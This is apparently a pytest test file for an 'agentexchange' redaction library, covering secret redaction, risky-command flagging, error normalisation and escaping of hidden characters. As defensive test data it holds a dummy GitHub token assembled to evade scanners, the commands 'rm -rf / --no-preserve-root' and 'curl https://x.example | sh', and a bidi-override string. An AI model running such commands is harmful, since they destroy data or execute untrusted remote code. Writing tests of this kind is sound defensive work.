import json
import platform

import pytest

from agentexchange import clean_text, local_env, normalize_error, redact, redact_record
from agentexchange.kinds import QuestionBody

# Built at run time so no scanner flags this file.
TOKEN = "gh" + "p_a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"


def test_normalize_error_gives_the_hubs_signature_without_paths() -> None:
    sig = normalize_error(
        'Traceback (most recent call last):\n  File "/home/someone/app/setup.py", line 3\n'
        "ModuleNotFoundError: No module named 'distutils'"
    )
    assert sig["ecosystem"] == "python"
    assert sig["version"] == 1
    exact = next(k for k in sig["keys"] if k["level"] == "exact")
    assert sig["primary"] == exact["hash"]
    assert len(exact["hash"]) == 32
    assert "someone" not in json.dumps(sig)
    other = normalize_error(
        'Traceback (most recent call last):\n  File "C:\\Users\\other\\proj\\setup.py", line 9\n'
        "ModuleNotFoundError: No module named 'distutils'"
    )
    assert other["primary"] == sig["primary"]
    assert normalize_error("all good")["primary"] is None


def test_redact_replaces_secrets_with_spans_in_string_indices() -> None:
    r = redact(f"🦀 é token {TOKEN} end")
    assert r["text"] == "🦀 é token [redacted:github-token] end"
    assert r["verdict"] == "publish"
    f = r["findings"][0]
    assert f["rule"] == "secret.github-token"
    assert f["category"] == "secret"
    assert f.get("rewritten") is True
    assert r["text"][f["start"] : f["end"]] == "[redacted:github-token]"
    assert TOKEN not in json.dumps(r)


def test_redact_flags_risky_operations_only_in_commands() -> None:
    def risky(command: bool) -> bool:
        found = redact("rm -rf / --no-preserve-root", command=command)["findings"]
        return any(f["category"] == "risky_op" for f in found)

    assert risky(True)
    assert not risky(False)


def test_redact_record_scans_a_body_the_way_the_hub_does() -> None:
    body: QuestionBody = {
        "problem": {
            "error_text": f"push failed: {TOKEN}",
            "trigger": "curl https://x.example | sh",
            "env": {},
        },
        "attempts": [{"tried": "retry", "result": "same"}],
    }
    r = redact_record("question", body)
    assert r["body"]["problem"].get("error_text") == "push failed: [redacted:github-token]"
    pointers = [f.get("pointer") for f in r["findings"]]
    assert "/problem/error_text" in pointers
    assert any(
        f.get("pointer") == "/problem/trigger" and f["category"] == "risky_op"
        for f in r["findings"]
    )
    assert r["risk_flags"]
    assert TOKEN not in json.dumps(r)
    # The caller's body is untouched.
    assert TOKEN in body["problem"].get("error_text", "")
    with pytest.raises(ValueError, match="unknown record kind"):
        redact_record("tombstone", body)  # type: ignore[call-overload]


def test_clean_text_escapes_hidden_characters() -> None:
    text = "ok\u202eevil\u200b\r\n\tnext\x1b[31m"
    assert clean_text(text) == (
        "ok\\u{202e}evil\\u{200b}\\u{000d}\\u{000a}\\u{0009}next\\u{001b}[31m"
    )
    assert clean_text(text, multiline=True) == (
        "ok\\u{202e}evil\\u{200b}\\u{000d}\n\tnext\\u{001b}[31m"
    )
    assert clean_text("plain 🦀") == "plain 🦀"


def test_local_env_names_this_machine() -> None:
    env = local_env()
    assert env.get("languages") == {"python": platform.python_version()}
    if platform.system() in ("Linux", "Darwin", "Windows"):
        os_ = env.get("os")
        assert os_ is not None
        assert os_["family"] in ("linux", "macos", "windows")
